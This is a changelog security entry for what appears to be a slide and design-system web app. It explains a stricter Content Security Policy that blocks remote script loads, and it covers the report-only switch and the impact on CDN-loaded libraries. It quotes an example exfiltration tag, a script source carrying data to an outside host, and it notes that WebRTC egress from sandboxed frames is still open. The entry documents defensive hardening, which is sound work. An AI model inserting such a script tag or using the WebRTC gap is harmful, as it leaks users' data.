### Security

- **The enforced CSP now blocks remote scripts (md-exfil T11, ADR-9).** The header now includes
  `default-src 'self'` and `script-src 'self' 'unsafe-inline'`. A script from a design system card, or from a slide that
  got through the sanitizer, can no longer load `<script src=https://host/x.js?d=<dados>>`: the load is
  blocked and reported (`csp_violation`), and the inline script of the slide editor and design systems keeps working.
  The two directives never receive origins from the allowed list, `blob:`, `'unsafe-eval'` or `*`.

  **Note:** a design system that loads a library from a CDN stops working; the library must be embedded
  in the zip. `CSP_EGRESS=report` in `app.yaml` (with a new deploy of the same build) removes these two directives along with the
  egress ones. Navigation of a sandboxed frame to an external host is
  blocked by `frame-src`; still open, as long as there is an inline script in a sandboxed frame, is WebRTC (STUN packet
  to an external host); closing it requires serving those frames from their own origin. The MCP App no longer generates the
  zod `eval` report (`jitless`).
